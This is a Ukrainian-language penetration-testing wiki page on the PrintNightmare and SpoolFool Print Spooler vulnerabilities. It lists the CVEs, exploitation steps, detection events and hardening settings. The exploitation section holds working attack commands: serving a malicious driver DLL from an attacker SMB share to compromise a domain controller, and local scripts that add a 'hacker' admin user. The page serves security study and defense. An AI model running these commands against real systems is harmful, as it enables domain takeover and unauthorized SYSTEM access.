# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (віддалене виконання коду / підвищення привілеїв через диспетчер черги друку Windows)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare — це загальна назва сімейства вразливостей у службі Windows **Диспетчер черги друку** , які дають змогу **виконувати довільний код із правами SYSTEM** і, коли диспетчер черги друку доступний через RPC, **віддалено виконувати код (RCE) на контролерах домену та файлових серверах**. Найчастіше використовувані CVE — це **CVE-2021-1675** (спочатку класифікована як LPE) і **CVE-2021-34527** (повноцінне RCE). Подальші проблеми, як-от **CVE-2021-34481 («Point & Print»)** і **CVE-2022-21999 («SpoolFool»)** , свідчать, що поверхню атаки досі далеко не повністю закрито.

Якщо вас цікавить **примусова автентифікація / ретрансляція** через диспетчер черги друку, а не **RCE/LPE через драйвери**, дивіться [цю іншу сторінку про зловживання примусовою автентифікацією через принтер](printers-spooler-service-abuse.md). Ця сторінка присвячена **завантаженню драйверів / DLL із правами SYSTEM**.

Щодо окремого **переповнення купи під час переліку форм** та обмеження досяжності в тому самому процесі, яке вимагає прав адміністратора й `SeDebugPrivilege`, див. [довжини виводу, задані викликачем, і рядки, упаковані з кінця](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Уразливі компоненти та CVE

| Рік | CVE | Коротка назва | Примітив | Примітки |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|«PrintNightmare № 1»|LPE|Виправлено в сукупному оновленні за червень 2021 року, але обхід виправлення — CVE-2021-34527|
|2021|CVE-2021-34527|«PrintNightmare»|RCE/LPE|`AddPrinterDriverEx` дає автентифікованим користувачам змогу завантажувати DLL драйвера з віддаленого спільного ресурсу; після серпня 2021 року для цього зазвичай потрібні послаблені політики Point & Print|
|2021|CVE-2021-34481|«Point & Print»|LPE|Встановлення непідписаних драйверів користувачами без прав адміністратора|
|2022|CVE-2022-21999|«SpoolFool»|LPE|Створення довільних каталогів → встановлення DLL — працює після виправлень 2021 року|

Усі вони зловживають одним із **методів RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) або використовують довірчі зв’язки в межах **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Методи експлуатації

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Компрометація контролера домену віддалено (CVE-2021-34527)

Автентифікований, але **непривілейований** користувач домену може запускати довільні DLL-файли від імені **NT AUTHORITY\SYSTEM** на віддаленому сервері диспетчера друку (часто це контролер домену), якщо:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Серед популярних PoC — **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) і модулі Benjamin Delpy `misc::printnightmare / lsa::addsid` у **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Локальне підвищення привілеїв (будь-яка підтримувана версія Windows, 2021–2024)

Цей самий API можна викликати **локально** , щоб завантажити драйвер із `C:\Windows\System32\spool\drivers\x64\3\` і отримати привілеї SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Сучасний аналіз на виправлених вузлах

На повністю оновленому вузлі загальнодоступні PoC для PrintNightmare часто не спрацьовують, оскільки тепер Windows за замовчуванням дозволяє встановлювати драйвери принтерів **лише адміністраторам** (`RestrictDriverInstallationToAdministrators=1` з 10 серпня 2021 року). Перш ніж запускати експлойт проти цілі, спершу перевірте, чи не скасовано в середовищі цю зміну безпеки для підтримки застарілих принтерів:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Зазвичай найважливішими є два слабкі значення:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

У Linux швидко перевірте, чи відкриває ціль відповідні інтерфейси RPC друку, перш ніж запускати PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Деякі новіші загальнодоступні інструменти також пропонують безпечніший процес **перевірки/переліку** перед надсиланням DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Якщо непривілейований користувач отримує `RPC_E_ACCESS_DENIED` (`0x8001011b`), зазвичай це означає, що діє стандартна поведінка після 2021 року, а не збій транспорту.

> У Windows 11 22H2 і новіших версіях клієнтів віддалений друк за замовчуванням використовує **RPC через TCP** , а **RPC через іменовані канали** (`\PIPE\spoolss`) вимкнено, якщо його явно не ввімкнути. Деякі старі PoC і нотатки для лабораторних робіт досі припускають, що іменований канал доступний.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Зловживання Package Point & Print у «виправлених» мережах

У багатьох корпоративних середовищах після початкових виправлень 2021 року **політики залишалися вразливими** , оскільки робочі процеси служби підтримки або серверів друку й далі вимагали, щоб користувачі без прав адміністратора встановлювали чи оновлювали драйвери. На практиці сценарій атаки такий:

- Якщо запити безпеки повністю вимкнені, **класичний PrintNightmare із довільною DLL** і досі є найкоротшим шляхом.
- Якщо ввімкнено `Only use Package Point and Print`, зазвичай потрібно перейти до сценарію зі **підписаним драйвером із підтримкою пакетів** , а не просто скинути DLL.<sup>[[3]](#references)</sup>
- Дослідження 2024 року показали, що **`Package Point and Print - Approved servers` саме по собі не є надійною межею довіри**: якщо зловмисник може підробити або перехопити розпізнавання імен одного із затверджених серверів друку, жертв усе одно можна перенаправити на шкідливий сервер, який проходить перевірки політики.<sup>[[4]](#references)</sup>
- Навіть поєднання посилення захисту UNC із примусовим використанням RPC через SMB може бути ненадійним, оскільки сучасні клієнти можуть **перемикатися на RPC через TCP**.<sup>[[4]](#references)</sup>

Ось чому сучасна експлуатація в стилі PrintNightmare часто більше пов’язана зі **зловживанням політикою розгортання принтерів у корпоративному середовищі** , ніж із незмінним повторним використанням оригінального PoC 2021 року.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) — обхід виправлень 2021 року

Виправлення Microsoft 2021 року заблокували віддалене завантаження драйверів, але **не посилили дозволи для каталогів**. SpoolFool зловживає параметром `SpoolDirectory`, щоб створити довільний каталог у `C:\Windows\System32\spool\drivers\`, помістити туди DLL із корисним навантаженням і змусити диспетчер черги друку завантажити її:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Експлойт працює на повністю оновлених Windows 7 → Windows 11 і Server 2012R2 → 2022, якщо не встановлено оновлення за лютий 2022 року<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Виявлення та пошук загроз

* **Журнали PrintService** — увімкніть канал *Microsoft-Windows-PrintService/Operational* і відстежуйте **ідентифікатор події 316** (додано/оновлено драйвер; зазвичай містить назви DLL) як для успішних, так і для невдалих спроб. Доповніть це даними про **ідентифікатори подій 808/811** , що вказують на підозрілі збої завантаження модулів/драйверів диспетчера черги друку.
* **Sysmon** — `Event ID 7` (завантаження образу) або `11/23` (запис/видалення файлу) у `C:\Windows\System32\spool\drivers\*`, якщо батьківський процес — **spoolsv.exe**.
* **Походження процесів** — створюйте сповіщення щоразу, коли **spoolsv.exe** запускає `cmd.exe`, `rundll32.exe`, PowerShell або будь-який неочікуваний дочірній процес без цифрового підпису.
* **Мережева телеметрія** — неочікувані отримання даних через SMB процесом `spoolsv.exe` із ресурсів, контрольованих зловмисником, або нетиповий трафік Printer RPC із серверів, які не повинні працювати як сервери друку, є важливими сигналами.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Пом’якшення ризиків і посилення захисту

1. **Установіть оновлення!** — установіть найновіше сукупне оновлення на кожному хості Windows, де інстальовано службу Print Spooler.
2. **Вимкніть диспетчер черги друку там, де він не потрібен**, особливо на контролерах домену:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Блокуйте віддалені підключення** , водночас дозволяючи локальний друк — групова політика: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Дозвольте Point & Print лише адміністраторам** , задавши:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Докладні інструкції наведено в статті Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Якщо вимоги бізнесу змушують установити `RestrictDriverInstallationToAdministrators=0`, вважайте всі інші політики принтерів лише **частковим заходом пом’якшення ризиків**. Щонайменше надавайте перевагу **драйверам із підтримкою пакетів**, увімкніть **Використовувати лише Point and Print із пакетами** і обмежте список **схвалених серверів для Point and Print із пакетами** конкретними серверами друку у внутрішньому лісі.<sup>[[3]](#references)</sup>
6. **Не вимикайте захист конфіденційності Printer RPC** лише для того, щоб виправити непрацюючі зіставлення принтерів. Середовища, де встановлено `RpcAuthnLevelPrivacyEnabled=0`, скасовують посилення захисту, запроваджене для **CVE-2021-1678** , і зазвичай потребують додаткової уваги під час перевірки.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Пов’язані дослідження та інструменти

* Модулі [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) — стандартна реалізація на Impacket із режимами `-check`, `-list` і `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) — оболонка з вбудованою доставкою через SMB, підтримкою кількох цілей і режимами `MS-RPRN` / `MS-PAR`
* Гострий кошмар друку (C#) / Виклик кошмару (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) — зловживання вразливим драйвером принтера, який надає сам користувач, через Point & Print із пакетами
* Експлойт SpoolFool і опис його роботи
* Мікропатчі 0patch для SpoolFool та інших вразливостей диспетчера друку

Якщо потрібно **примусово ініціювати автентифікацію** через диспетчер друку, а не завантажувати драйвер, перейдіть до розділу [зловживання службою диспетчера друку принтерів](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Microsoft — KB5005652: керування новою поведінкою інсталяції драйверів за замовчуванням для Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak — SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n — практичний посібник із PrintNightmare у 2024 році](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n — PrintNightmare ще не минув](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Александре Боржес — Експлуатація реверс-інжинірингу ER 11 (повне дослідження у PDF)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
